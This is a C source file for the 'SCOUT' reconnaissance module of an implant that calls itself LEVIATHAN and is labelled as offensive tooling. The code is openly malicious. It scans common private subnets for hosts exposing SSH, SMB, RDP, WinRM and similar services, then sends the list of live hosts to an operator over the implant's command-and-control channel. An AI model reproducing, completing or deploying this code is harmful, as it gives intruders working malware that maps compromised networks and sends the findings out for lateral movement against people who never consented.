/*
 * LEVIATHAN — SCOUT (Tier 3, Offense)
 * Local-network reconnaissance. Walks the most common private subnets
 * (192.168.0/1, 10.0.0) and probes one well-known port per host with
 * a 200 ms non-blocking connect. Hits are packed into a small report
 * and shipped to the operator via lv_c2_send.
 *
 * Strictly WinSock2 — no raw sockets, no PCAP. One port per host;
 * deep-scanning is left to the operator-side tooling.
 */

#include "../include/roles.h"

static const u16 g_probe_ports[] = { 22, 23, 80, 135, 139, 443, 445,
                                       3389, 5985, 5986, 8080, 0 };
static const char *g_subnets[] = { "192.168.0", "192.168.1", "10.0.0", NULL };

void lv_role_scout(void) {
    u8 report[1024];
    u32 rlen = 0;
    *(u16 *)(report + rlen) = 0x5343;      /* "SC" — scout header */
    rlen += 2;

    for (u32 s = 0; g_subnets[s] && rlen + 16 < sizeof(report); s++) {
        for (u32 h = 1; h < 255 && rlen + 16 < sizeof(report); h++) {
            char ipv4[24];
            int written = snprintf(ipv4, sizeof(ipv4), "%s.%u", g_subnets[s], h);
            if (written <= 0) continue;

            struct sockaddr_in tgt = { 0 };
            tgt.sin_family = AF_INET;
            tgt.sin_addr.s_addr = inet_addr(ipv4);
            if (tgt.sin_addr.s_addr == INADDR_NONE) continue;

            for (u32 p = 0; g_probe_ports[p]; p++) {
                SOCKET sck = socket(AF_INET, SOCK_STREAM, 0);
                if (sck == INVALID_SOCKET) break;

                tgt.sin_port = htons(g_probe_ports[p]);
                DWORD tmo = 200;
                setsockopt(sck, SOL_SOCKET, SO_RCVTIMEO, (char *)&tmo, sizeof(tmo));
                setsockopt(sck, SOL_SOCKET, SO_SNDTIMEO, (char *)&tmo, sizeof(tmo));

                u32 nb = 1;
                ioctlsocket(sck, FIONBIO, &nb);
                connect(sck, (struct sockaddr *)&tgt, sizeof(tgt));
                fd_set wset;
                FD_ZERO(&wset); FD_SET(sck, &wset);
                struct timeval tv = { 0, 200000 };
                int sel = select(0, NULL, &wset, NULL, &tv);

                if (sel > 0) {
                    int err = 0; int errlen = sizeof(err);
                    getsockopt(sck, SOL_SOCKET, SO_ERROR, (char *)&err, &errlen);
                    if (err == 0 && rlen + 16 < sizeof(report)) {
                        report[rlen++] = (u8)g_probe_ports[p] & 0xFF;
                        report[rlen++] = (u8)(g_probe_ports[p] >> 8);
                        rlen += snprintf((char *)(report + rlen),
                                          sizeof(report) - rlen - 1,
                                          "%s", ipv4);
                        report[rlen++] = 0;
                    }
                }
                closesocket(sck);
                break;     /* one port per host */
            }
        }
    }

    if (rlen > 2) lv_c2_send(report, rlen);
}
